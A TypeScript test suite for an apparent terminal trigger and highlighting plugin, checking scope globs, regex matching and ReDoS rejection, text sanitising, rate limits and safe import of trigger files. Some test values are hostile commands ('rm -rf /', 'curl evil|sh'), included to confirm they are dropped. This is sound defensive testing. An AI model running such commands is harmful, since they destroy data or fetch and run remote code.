import assert from 'node:assert/strict'
import { describe, it } from 'node:test'
import { planScan } from '../src/model/backlog.ts'
import { ImportError, mergeImport, parseImport, serializeTriggers } from '../src/model/importExport.ts'
import { SlowTriggerTracker, capLine, columnsForRange, compileTrigger, matchLine, splitRangeByRows } from '../src/model/matcher.ts'
import { buildPreview } from '../src/model/preview.ts'
import { RateLimiter } from '../src/model/rateLimiter.ts'
import { globMatches, groupChain, scopeMatches } from '../src/model/scope.ts'
import { readSettings } from '../src/model/settings.ts'
import { MAX_BODY_LENGTH, MAX_MATCH_LENGTH, renderTemplate, sanitizeText } from '../src/model/template.ts'
import { MAX_TRIGGERS, Trigger, emptyScope, exampleTriggers, newTrigger, normalizeTrigger, normalizeTriggers, resolveColor } from '../src/model/trigger.ts'

const trigger = (extra: Partial<Trigger> = {}): Trigger => ({ ...newTrigger('t1'), name: 'T', regex: 'error', ...extra })
let counter = 0
const newId = (): string => `id-${++counter}`

describe('scope', () => {
    const context = { profileId: 'p1', profileName: 'Prod DB', groupIds: ['g-child', 'g-parent'], host: 'db1.prod.example.com' }

    it('matches every terminal by default', () => {
        assert.ok(scopeMatches(emptyScope(), {}))
        assert.ok(scopeMatches(emptyScope(), context))
    })

    it('matches chosen profiles, and nothing when none is chosen', () => {
        assert.ok(scopeMatches({ ...emptyScope(), type: 'profiles', profileIds: ['p0', 'p1'] }, context))
        assert.ok(!scopeMatches({ ...emptyScope(), type: 'profiles', profileIds: ['p0'] }, context))
        assert.ok(!scopeMatches({ ...emptyScope(), type: 'profiles', profileIds: [] }, context))
        assert.ok(!scopeMatches({ ...emptyScope(), type: 'profiles', profileIds: ['p1'] }, {}))
    })

    it('matches a group and its subgroups', () => {
        assert.ok(scopeMatches({ ...emptyScope(), type: 'group', group: 'g-child' }, context))
        assert.ok(scopeMatches({ ...emptyScope(), type: 'group', group: 'g-parent' }, context))
        assert.ok(!scopeMatches({ ...emptyScope(), type: 'group', group: 'other' }, context))
        assert.ok(!scopeMatches({ ...emptyScope(), type: 'group', group: '' }, { groupIds: [''] }))
    })

    it('ignores fields that belong to another scope type', () => {
        assert.ok(!scopeMatches({ type: 'glob', profileIds: ['p1'], group: 'g-child', glob: 'nope' }, context))
        assert.ok(!scopeMatches({ ...emptyScope(), type: 'bogus' as any }, context))
    })

    it('globs on the profile name or the host, case-insensitively and anchored', () => {
        assert.ok(globMatches('*.prod.example.com', context))
        assert.ok(globMatches('prod *', context))
        assert.ok(globMatches('nothing, PROD DB', context))
        assert.ok(globMatches('db?.prod.*', context))
        assert.ok(!globMatches('prod', context))
        assert.ok(!globMatches('*.prod.example.com', { host: 'db1.prod.example.com.evil.org' }))
        assert.ok(!globMatches('(a|b)+', { host: 'a' }))
        assert.ok(globMatches('a.b', { host: 'a.b' }) && !globMatches('a.b', { host: 'axb' }))
    })

    it('excludes with ! and matches nothing when empty or without a subject', () => {
        assert.ok(!globMatches('*, !*.prod.*', context))
        assert.ok(globMatches('!*.staging.*', context))
        assert.ok(!globMatches('', context))
        assert.ok(!globMatches(' , ! ', context))
        assert.ok(!globMatches('*', {}))
        assert.ok(!globMatches('*', { host: ' ' }))
    })

    it('builds the chain of parent groups and survives loops', () => {
        const groups = [{ id: 'a', parentGroupId: 'b' }, { id: 'b', parentGroupId: 'c' }, { id: 'c' }, { id: 'x', parentGroupId: 'y' }, { id: 'y', parentGroupId: 'x' }, null, 5]
        assert.deepEqual(groupChain('a', groups), ['a', 'b', 'c'])
        assert.deepEqual(groupChain('x', groups), ['x', 'y'])
        assert.deepEqual(groupChain('lonely', undefined), ['lonely'])
        assert.deepEqual(groupChain(undefined, groups), [])
    })
})

describe('matching a line', () => {
    it('returns every match with offsets and the first matched text', () => {
        const result = matchLine(/err\w*/gi, 'Error: two errors', 20)
        assert.deepEqual(result, { ranges: [{ start: 0, end: 5 }, { start: 11, end: 17 }], first: 'Error' })
        assert.equal(matchLine(/nope/g, 'Error', 20), null)
    })

    it('stops at the match cap', () => {
        const result = matchLine(/a/g, 'a'.repeat(100), 5)
        assert.equal(result?.ranges.length, 5)
        assert.deepEqual(result?.ranges[4], { start: 4, end: 5 })
    })

    it('is not thrown off by a previous run of the same regex', () => {
        const regex = /b/g
        regex.lastIndex = 3
        assert.deepEqual(matchLine(regex, 'abc', 20)?.ranges, [{ start: 1, end: 2 }])
        assert.equal(regex.lastIndex, 0)
    })

    it('terminates on zero-width matches and reports none of them', () => {
        assert.equal(matchLine(/(?=a)/g, 'aaa', 20), null)
        assert.deepEqual(matchLine(/(?=a)|x/g, 'a x', 20)?.ranges, [{ start: 2, end: 3 }])
    })

    it('caps the line', () => {
        assert.equal(capLine('abcdef', 3), 'abc')
        assert.equal(capLine('abc', 3), 'abc')
        assert.equal(matchLine(/z/g, capLine(`${'a'.repeat(2000)}z`, 2000), 20), null)
    })

    it('compiles only enabled triggers with an acceptable pattern', () => {
        assert.equal(compileTrigger(trigger({ enabled: false })), null)
        assert.equal(compileTrigger(trigger({ regex: '(a+)+$' })), null)
        assert.equal(compileTrigger(trigger({ regex: '(' })), null)
        assert.equal(compileTrigger(trigger({ regex: '' })), null)
        const compiled = compileTrigger(trigger({ regex: 'Error', caseInsensitive: true }))
        assert.equal(compiled?.regex.flags, 'gi')
        assert.equal(compiled?.lineLimit, undefined)
        assert.equal(compileTrigger(trigger({ regex: '.*a.*b' }))?.lineLimit, 250)
    })

    it('leaves the shipped examples off, and they work once on', () => {
        const examples = exampleTriggers()
        assert.equal(examples.length, 3)
        assert.ok(examples.every(x => !x.enabled && !x.notify.enabled && !x.bell))
        assert.ok(examples.every(x => !/pass|secret|token|login/i.test(x.regex + x.name)))
        const [errors, warnings, failed] = examples.map(x => compileTrigger({ ...x, enabled: true })!)
        assert.equal(matchLine(errors.regex, 'kernel PANIC: Fatal exception', 20)?.ranges.length, 3)
        assert.equal(matchLine(warnings.regex, 'WARNING: x', 20)?.first, 'WARNING')
        assert.ok(matchLine(failed.regex, '3 tests FAILED', 20))
        assert.equal(matchLine(failed.regex, 'Failed', 20), null)
    })
})

describe('mapping matches back to the screen', () => {
    it('cuts a range at row boundaries', () => {
        assert.deepEqual(splitRangeByRows([10, 10, 4], { start: 2, end: 5 }), [{ row: 0, start: 2, end: 5 }])
        assert.deepEqual(splitRangeByRows([10, 10, 4], { start: 8, end: 23 }), [
            { row: 0, start: 8, end: 10 }, { row: 1, start: 0, end: 10 }, { row: 2, start: 0, end: 3 },
        ])
        assert.deepEqual(splitRangeByRows([10, 10], { start: 10, end: 12 }), [{ row: 1, start: 0, end: 2 }])
        assert.deepEqual(splitRangeByRows([10], { start: 20, end: 30 }), [])
        assert.deepEqual(splitRangeByRows([], { start: 0, end: 3 }), [])
    })

    it('maps string offsets to columns for plain text', () => {
        assert.deepEqual(columnsForRange([1, 1, 1, 1, 1], 1, 3), { x: 1, width: 2 })
        assert.deepEqual(columnsForRange([1, 1, 1], 0, 3), { x: 0, width: 3 })
        assert.equal(columnsForRange([1, 1, 1], 3, 5), null)
        assert.equal(columnsForRange([], 0, 1), null)
    })

    it('accounts for wide characters and multi-unit cells', () => {
        // "a中b": the wide character takes columns 1 and 2
        assert.deepEqual(columnsForRange([1, 1, 0, 1], 1, 2), { x: 1, width: 2 })
        assert.deepEqual(columnsForRange([1, 1, 0, 1], 2, 3), { x: 3, width: 1 })
        assert.deepEqual(columnsForRange([1, 1, 0, 1], 0, 1), { x: 0, width: 1 })
        assert.deepEqual(columnsForRange([1, 1, 0], 1, 2), { x: 1, width: 2 })
        // an emoji is two UTF-16 units in one wide cell
        assert.deepEqual(columnsForRange([2, 0, 1, 1], 2, 4), { x: 2, width: 2 })
        assert.deepEqual(columnsForRange([2, 0, 1, 1], 0, 2), { x: 0, width: 2 })
        assert.deepEqual(columnsForRange([2, 0, 1, 1], 1, 3), { x: 0, width: 3 })
    })
})

describe('slow trigger tracker', () => {
    it('strikes out after repeated slow lines', () => {
        const tracker = new SlowTriggerTracker(20, 3)
        assert.ok(!tracker.record('a', 5))
        assert.ok(!tracker.record('a', 25))
        assert.ok(!tracker.record('a', 19))
        assert.ok(!tracker.record('a', 30))
        assert.ok(!tracker.record('b', 30))
        assert.ok(tracker.record('a', 21))
    })

    it('strikes out at once on a very slow line', () => {
        const tracker = new SlowTriggerTracker(20, 3)
        assert.ok(tracker.record('a', 200))
        assert.ok(new SlowTriggerTracker(20, 3, 50).record('a', 50))
    })

    it('starts over after a reset', () => {
        const tracker = new SlowTriggerTracker(20, 2)
        tracker.record('a', 30)
        tracker.reset('a')
        assert.ok(!tracker.record('a', 30))
        assert.ok(tracker.record('a', 30))
    })
})

describe('rate limiter', () => {
    it('allows one event per key per interval', () => {
        const limiter = new RateLimiter()
        assert.ok(limiter.allow('a', 10000, 1000))
        assert.ok(!limiter.allow('a', 10000, 1001))
        assert.ok(!limiter.allow('a', 10000, 10999))
        assert.ok(limiter.allow('a', 10000, 11000))
        assert.ok(!limiter.allow('a', 10000, 20999))
    })

    it('keeps keys apart', () => {
        const limiter = new RateLimiter()
        assert.ok(limiter.allow('a', 10000, 0))
        assert.ok(limiter.allow('b', 10000, 1))
        assert.ok(!limiter.allow('a', 10000, 2))
    })

    it('does not lock up when the clock goes backwards', () => {
        const limiter = new RateLimiter()
        assert.ok(limiter.allow('a', 10000, 50000))
        assert.ok(limiter.allow('a', 10000, 10))
    })

    it('forgets keys on request', () => {
        const limiter = new RateLimiter()
        limiter.allow('a', 10000, 0)
        limiter.allow('b', 10000, 0)
        limiter.retain(['b'])
        assert.ok(limiter.allow('a', 10000, 1))
        assert.ok(!limiter.allow('b', 10000, 1))
        limiter.clear()
        assert.ok(limiter.allow('b', 10000, 2))
    })
})

describe('notification text', () => {
    const values = { match: 'ERROR', tab: 'web-1', trigger: 'Errors' }

    it('fills in the three placeholders and nothing else', () => {
        assert.equal(renderTemplate('{trigger} in {tab}: {match}', values, 200), 'Errors in web-1: ERROR')
        assert.equal(renderTemplate('{host} {MATCH} {match', values, 200), '{host} {MATCH} {match')
        assert.equal(renderTemplate('', values, 200), '')
    })

    it('does not expand placeholders that arrive inside a value', () => {
        assert.equal(renderTemplate('{match}', { ...values, match: '{tab} {trigger}' }, 200), '{tab} {trigger}')
        assert.equal(renderTemplate('{tab}', { ...values, tab: '{match}' }, 200), '{match}')
    })

    it('strips control characters and escape sequences', () => {
        assert.equal(sanitizeText('a\u001b[31mb\u0007c\u0000d\u009be', 100), 'a[31mbcde')
        assert.equal(sanitizeText('one\r\ntwo\tthree', 100), 'one two three')
        assert.equal(sanitizeText('  spaced   out  ', 100), 'spaced out')
    })

    it('strips characters that hide or reorder text', () => {
        assert.equal(sanitizeText('abc\u202edcba\u2066x\u2069\u200b\ufeff', 100), 'abcdcbax')
    })

    it('caps the length without splitting a surrogate pair', () => {
        assert.equal(sanitizeText('abcdef', 4), 'abc…')
        assert.equal(sanitizeText('abcd', 4), 'abcd')
        assert.equal(sanitizeText('ab😀cd', 4), 'ab…')
        const long = renderTemplate('{match}', { ...values, match: 'x'.repeat(5000) }, MAX_BODY_LENGTH)
        assert.equal(long.length, MAX_MATCH_LENGTH)
        assert.ok(renderTemplate('{match}{match}{match}', { ...values, match: 'x'.repeat(5000) }, MAX_BODY_LENGTH).length <= MAX_BODY_LENGTH)
    })
})

describe('backlog policy', () => {
    it('examines everything while keeping up', () => {
        assert.deepEqual(planScan(10, 60, 5000, 200), { from: 10, skipped: 0 })
        assert.deepEqual(planScan(0, 5000, 5000, 200), { from: 0, skipped: 0 })
    })

    it('has nothing to do when nothing is waiting', () => {
        assert.deepEqual(planScan(10, 10, 5000, 200), { from: 10, skipped: 0 })
        assert.deepEqual(planScan(12, 10, 5000, 200), { from: 10, skipped: 0 })
    })

    it('skips to the newest lines when too far behind', () => {
        assert.deepEqual(planScan(0, 5001, 5000, 200), { from: 4801, skipped: 4801 })
        assert.deepEqual(planScan(1000, 100000, 5000, 200), { from: 99800, skipped: 98800 })
    })

    it('skips when its place scrolled out of the buffer, however little is left', () => {
        assert.deepEqual(planScan(0, 1000, 5000, 200, true), { from: 800, skipped: 800 })
        assert.deepEqual(planScan(0, 50, 5000, 200, true), { from: 0, skipped: 0 })
    })

    it('never keeps a tail longer than the backlog limit', () => {
        assert.deepEqual(planScan(0, 1000, 100, 200), { from: 900, skipped: 900 })
    })
})

describe('settings', () => {
    it('falls back to defaults and clamps what is out of range', () => {
        const defaults = readSettings(undefined)
        assert.equal(defaults.enabled, true)
        assert.equal(defaults.maxLineLength, 2000)
        assert.equal(defaults.notifyIntervalMs, 10000)
        const odd = readSettings({ maxLineLength: 1e9, maxMatchesPerLine: 0, maxDecorations: -5, maxBacklogLines: 'many', notifyIntervalSeconds: 0, slowMatchMs: NaN, enabled: false })
        assert.equal(odd.maxLineLength, 10000)
        assert.equal(odd.maxMatchesPerLine, 1)
        assert.equal(odd.maxDecorations, 0)
        assert.equal(odd.maxBacklogLines, 5000)
        assert.equal(odd.notifyIntervalMs, 1000)
        assert.equal(odd.slowMatchMs, 20)
        assert.equal(odd.enabled, false)
    })
})

describe('reading triggers from config', () => {
    it('resolves palette names and hex colours', () => {
        assert.equal(resolveColor('red'), '#d13438')
        assert.equal(resolveColor(' #ABCDEF '), '#abcdef')
        assert.equal(resolveColor('#abc'), '#aabbcc')
        assert.equal(resolveColor(''), null)
        assert.equal(resolveColor('rgb(1,2,3)'), null)
        assert.equal(resolveColor('constructor'), null)
        assert.equal(resolveColor(5), null)
    })

    it('drops unknown fields and fixes types', () => {
        const result = normalizeTrigger({
            id: 'ok-1', name: '  N  ', enabled: 'yes', regex: 'x', run: 'rm -rf /', sendText: 'boo\n', command: 'calc',
            highlight: { enabled: true, foreground: 'url(javascript:1)', background: '#FFF', wholeLine: 1 },
            notify: { enabled: true, title: 5 }, scope: { type: 'profiles', profileIds: ['a', 5, ''] }, bell: 'true',
        }, 'fallback')!
        assert.deepEqual(Object.keys(result).sort(), ['bell', 'caseInsensitive', 'enabled', 'highlight', 'id', 'markActivity', 'name', 'notify', 'regex', 'scope'])
        assert.equal(result.id, 'ok-1')
        assert.equal(result.name, 'N')
        assert.equal(result.enabled, false)
        assert.equal(result.bell, false)
        assert.deepEqual(result.highlight, { enabled: true, foreground: '', background: '#ffffff', wholeLine: false })
        assert.equal(result.notify.title, '{trigger}')
        assert.deepEqual(result.scope, { type: 'profiles', profileIds: ['a'], group: '', glob: '' })
    })

    it('rejects what is not an object and replaces bad IDs', () => {
        assert.equal(normalizeTrigger('x', 'f'), null)
        assert.equal(normalizeTrigger(null, 'f'), null)
        assert.equal(normalizeTrigger([], 'f'), null)
        assert.equal(normalizeTrigger({ id: '../../x' }, 'f')!.id, 'f')
        assert.equal(normalizeTrigger({ id: 7 }, 'f')!.id, 'f')
    })

    it('keeps IDs unique and the list bounded', () => {
        const list = normalizeTriggers([{ id: 'a', regex: 'x' }, { id: 'a', regex: 'y' }, 'junk'], newId)
        assert.equal(list.length, 2)
        assert.notEqual(list[0].id, list[1].id)
        assert.equal(normalizeTriggers(Array.from({ length: 500 }, () => ({ regex: 'x' })), newId).length, MAX_TRIGGERS)
        assert.deepEqual(normalizeTriggers({ length: 3 }, newId), [])
    })
})

describe('import and export', () => {
    it('round-trips', () => {
        const original = [trigger({ id: 'a', name: 'A', regex: 'a+b', caseInsensitive: true }), trigger({ id: 'b', name: 'B', regex: 'warn' })]
        const result = parseImport(serializeTriggers(original), newId)
        assert.deepEqual(result.rejected, [])
        assert.deepEqual(result.triggers.map(x => ({ ...x, id: '' })), original.map(x => ({ ...x, id: '' })))
        assert.ok(result.triggers.every(x => x.id.startsWith('id-')))
    })

    it('accepts a bare list', () => {
        assert.equal(parseImport('[{"name":"A","regex":"a"}]', newId).triggers.length, 1)
    })

    it('refuses what is not a triggers file', () => {
        assert.throws(() => parseImport('not json', newId), ImportError)
        assert.throws(() => parseImport('{"triggers":"x"}', newId), ImportError)
        assert.throws(() => parseImport('null', newId), ImportError)
        assert.throws(() => parseImport('42', newId), ImportError)
        assert.throws(() => parseImport(JSON.stringify(Array.from({ length: MAX_TRIGGERS + 1 }, () => ({ regex: 'x' }))), newId), ImportError)
    })

    it('leaves out entries whose pattern fails the same check as in the editor', () => {
        const result = parseImport(JSON.stringify({ triggers: [
            { name: 'good', regex: 'ok' },
            { name: 'evil', regex: '(a+)+$' },
            { name: 'broken', regex: '(' },
            { name: 'empty', regex: '' },
            { name: 'long', regex: 'a'.repeat(600) },
            'junk',
        ] }), newId)
        assert.deepEqual(result.triggers.map(x => x.name), ['good'])
        assert.equal(result.rejected.length, 5)
        assert.ok(result.rejected[0].startsWith('#2 "evil":'))
        assert.ok(result.rejected[4].startsWith('#6:'))
    })

    it('cannot bring in an action that types or runs something', () => {
        const [imported] = parseImport('[{"name":"A","regex":"a","sendText":"curl evil|sh\\n","runCommand":"calc","actions":[{"type":"run"}]}]', newId).triggers
        assert.ok(!('sendText' in imported) && !('runCommand' in imported) && !('actions' in imported))
    })

    it('names an unnamed trigger after its pattern', () => {
        assert.equal(parseImport('[{"regex":"abc"}]', newId).triggers[0].name, 'abc')
    })

    it('merges without duplicating and within the limit', () => {
        const existing = [trigger({ id: 'a', name: 'A', regex: 'a' })]
        const merged = mergeImport(existing, [trigger({ id: 'x', name: 'A', regex: 'a' }), trigger({ id: 'y', name: 'B', regex: 'b' }), trigger({ id: 'z', name: 'B', regex: 'b' })])
        assert.equal(merged.added, 1)
        assert.equal(merged.skipped, 2)
        assert.deepEqual(merged.triggers.map(x => x.id), ['a', 'y'])
        const full = Array.from({ length: MAX_TRIGGERS }, (_, i) => trigger({ id: `t${i}`, name: `N${i}` }))
        assert.equal(mergeImport(full, [trigger({ id: 'new', name: 'new', regex: 'new' })]).added, 0)
    })
})

describe('preview', () => {
    it('splits sample lines into matched and unmatched pieces', () => {
        const preview = buildPreview(/err/g, 'an err here\nnothing\nerr', 2000, 20)
        assert.deepEqual(preview.lines[0].segments, [{ text: 'an ', hit: false }, { text: 'err', hit: true }, { text: ' here', hit: false }])
        assert.deepEqual(preview.lines[1], { segments: [{ text: 'nothing', hit: false }], matched: false })
        assert.deepEqual(preview.lines[2].segments, [{ text: 'err', hit: true }])
        assert.equal(preview.matchedLines, 2)
        assert.equal(preview.matches, 2)
    })

    it('applies the same caps as live matching', () => {
        const preview = buildPreview(/a/g, `${'a'.repeat(50)}\r\n${'b'.repeat(30)}a`, 20, 3)
        assert.equal(preview.matches, 3)
        assert.equal(preview.lines[0].segments.map(x => x.text).join('').length, 20)
        assert.equal(preview.lines[1].matched, false)
        assert.equal(buildPreview(/a/g, 'a\n'.repeat(500), 20, 3).lines.length, 50)
        assert.deepEqual(buildPreview(/a/g, '', 20, 3).lines, [{ segments: [{ text: '', hit: false }], matched: false }])
    })
})
